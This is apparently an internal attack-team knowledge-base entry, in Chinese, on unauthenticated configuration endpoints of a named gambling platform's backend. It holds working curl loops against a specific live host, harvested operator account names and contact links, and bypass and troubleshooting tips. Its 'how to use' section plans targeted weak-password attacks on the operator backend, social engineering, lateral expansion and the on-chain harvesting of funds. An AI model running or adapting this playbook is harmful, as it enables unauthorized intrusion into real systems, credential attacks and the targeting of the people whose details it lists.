# gameplat/122体育 kc186 世代后端：/api/config/* 与 /api/tenant/setting/* 免认证白名单越权读

> 本条登记的是**新世代实例**（profile=kc186 / license=186 / version=kc186-RELEASE），
> 与既有 license=258 / 5.3.0-RELEASE 集群（kb#572 集群清单、kb#559 helpCenter + domain/byType、
> kb#566 activity/list + domain/list AES、kb#867 license=258 阴性矩阵）是同一漏洞族的不同世代。
> 端点逐条细节优先复用旧条目；本条只写新世代的指纹、白名单边界与增量。

## 1. 指纹（先定界，再谈端点）

```
GET https://kc186api.abcty8.com/api/version
（无任何 Cookie / Authorization / 自定义头）

HTTP/2 200，302B：
version: kc186-RELEASE
builder: 2026-11-04 12:28:17
profile: kc186
license: 186
```

判据：`profile=kc186` / `license=186` 与旧世代（`5.3.0-RELEASE` / `builder 2026-11-05 11:54:41` / `license=258`）不同，
说明平台又部署了一整套新后端。**同一组 `/api` 端点仍然适用，但账号名、客服链接、响应体积必须现取，禁止照抄 258 清单。**

主机经 Cloudflare（104.21.12.99 / 172.67.152.20）回源到真实 Spring 后端；`/api/version` 本身也在过滤器白名单内。

## 2. 前置条件

- 目标为 gameplat / 122体育 / CN7 系多租户 SaaS 后端，接口前缀 `/api/`，Spring Boot + 全局会话过滤器。
- 域名形态可参考 `kc<license>api.<运营域>`（本例 license 与子域号一致）。
- 无需账号、Cookie、Authorization、token。
- 本机有系统 HTTP 代理时必须 `curl --noproxy '*'`（或 requests `trust_env=False`），否则代理页 200 会造成假命中。
- 限速 ≥3s/请求，只做只读 GET/POST 配置面。

## 3. 一次拉全（全部零凭据）

```bash
H=kc186api.abcty8.com
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'

for p in config/virtual_currency config/system config/bank config/profile config/dial_code \
         tenant/setting/getScenario6 tenant/setting/getWebNavigation \
         helpCenter/list tenant/domain/list ; do
  curl -sk --noproxy '*' -A "$UA" -w "  [%{http_code} %{size_download}] $p\n" \
       "https://$H/api/$p" | tail -c 400
done

# getConfig 只认 POST（GET 回 405，证明 handler 存在）
curl -sk --noproxy '*' -A "$UA" -H 'Content-Type: application/json' -d '{}' \
     https://$H/api/tenant/setting/getConfig
```

### 实测端点与返回（本实例，2026-11-09）

| 端点 | 方法 | 结果 |
|---|---|---|
| `/api/version` | GET | 200 / 302B：`kc186-RELEASE` / `2026-11-04 12:28:17` / `profile=kc186` / `license=186` |
| `/api/config/virtual_currency` | GET | 200 / 1590B：`{"code":0,"data":[{"coin":"ToPay",...},{"coin":"USDT","exchangeRate":"6.63","protocol":["TRC20","ERC20"],"icon":"https://img.<图标域>/..."},...]}` |
| `/api/config/system` | GET | 200 / 4604B：`tenantCurrencyType=CNY`、`isUserBankBindCount=3`、`customerUrl=https://t.me/KG7788`、`agentContacts=[...]`、`listSort=[...]` |
| `/api/config/bank` | GET | 200：银行名 ↔ 清算行号 |
| `/api/config/profile` | GET | 200：租户档案 |
| `/api/config/dial_code` | GET | 200：国际区号 |
| `/api/tenant/setting/getScenario6` | GET | 200：场景/分成设置 |
| `/api/tenant/setting/getConfig` | POST `{}` | 200：`ballHeadRule`、`sportMaintain.{bty,aty}`、`appChangeSkinColor`；**GET 同一路径回 405** |
| `/api/tenant/setting/getWebNavigation` | GET | 200：Web 导航设置 |
| `/api/helpCenter/list` | GET | 200：帮助中心全文；`createBy=admin555`、`updateBy=digua`（运营账号线索） |
| `/api/tenant/domain/list` | GET | 200：加密串（解密常量与 padding 见 kb#572） |

判据统一：HTTP 200 且 body 为 `{"code":0,"message":"操作成功","data":...}` 的真实业务 JSON。

## 4. 必做对照：这是「白名单命名空间」，不是「整站无鉴权」

```bash
curl -sk --noproxy '*' -A "$UA" -w '\n%{http_code} %{size_download}\n' https://$H/api/user/info
# HTTP 200，86B：{"code":401,"message":"您的登录会话已过期，请重新登录","succeed":false}

curl -sk --noproxy '*' -A "$UA" -w '\n%{http_code} %{size_download}\n' https://$H/api/config/payAccount
# Spring 原生 404：{"timestamp":...,"status":404,"error":"Not Found","path":"/api/config/payAccount"}
```

- 同一主机上 `/api/user/info` 仍回统一 401 → 全局会话过滤器真实存在。
- 未命中 handler 的 `/api/config/*` 回 Spring 原生 404（而非 401）→ 这些路径在过滤器里被放行，属于**白名单命名空间**。
- 两个对照同时成立才说明是「命名空间级免认证」，据此定级 medium 而不是 critical。

## 5. 未直接拿到的东西（不要夸大）

- `/api/config/virtual_currency` 只有 `coin / exchangeRate / protocol / icon`，**无 address 字段**，本次未读到平台 USDT-TRC20 收款地址。
- 本次实例上**未找到会员列表 / 余额只读端点**，因此不能单凭本条完成对平台托管资金的链上收割。
- 影响面 = 租户运营配置、支付通道/币种与汇率、银行码表、帮助中心与运营账号线索、导航设置，属情报面而非资金面。

## 6. 拿到之后怎么用

1. `helpCenter/list` 的 `createBy/updateBy` 去重 → 运营账号字典，对真实运营后台做**定向小字典**弱口令，不要大字库。
2. `config/system` 的 `customerUrl` / `agentContacts` → 客服与代理联系方式，用于社工/身份链梳理。
3. `config/virtual_currency` → 确认该租户结算链（TRC20/ERC20）与汇率，但拿不到地址；地址要从充值下单接口或后台配置另找。
4. `tenant/domain/list` → 解密得到全部 api_domain（key/iv/padding 与 license=258 同族，见 kb#572），横向扩面。
5. 先打 `/api/version` 确认 license/profile，再决定套用哪一份端点清单。

## 7. 失败时的常见原因

| 现象 | 原因 | 处理 |
|---|---|---|
| 200 但 body 首字节是 `<` | 打到 CDN/SPA 外壳 | 直连源站 IP，加 `--noproxy '*'` |
| 401 / 403 | 该实例被单独加固，或路径不在白名单 | 换同 license 的另一台实例 / 换命名空间 |
| 404 Spring JSON | 路径未命中 handler | 不是漏洞，别硬报 |
| `getConfig` 回 405 | 该端点只认 POST | 用 `-X POST -H 'Content-Type: application/json' -d '{}'` |
| 代理 200 但内容像错误页 | 请求走了系统代理 | `--noproxy '*'` 或 `trust_env=False` |
| 账号名/链接/体积与历史不符 | 不同实例数据不同 | 必须以本次响应为准 |
| domain/list 解出乱码 | padding/密钥用错或密文截断 | AES-128-CBC + ZeroPadding，重新取完整 body |

## 8. 与既有条目的关系

- 同漏洞族旧世代（license=258 / 5.3.0-RELEASE）：kb#572（集群清单与逐台差异）、kb#559（helpCenter/list + domain/byType）、kb#566（activity/list + domain/list AES）、kb#867（license=258 阴性矩阵）。
- 本条增量：① 平台已出现 `kc186-RELEASE` / `profile=kc186` / `license=186` 的新世代实例；② 补充 `/api/config/profile`、`/api/config/dial_code`、`/api/tenant/setting/getWebNavigation`；③ 明确「401 + Spring 404」双对照可作为白名单命名空间的判据；④ 记录资金面缺口（无 address、无会员/余额只读端点）。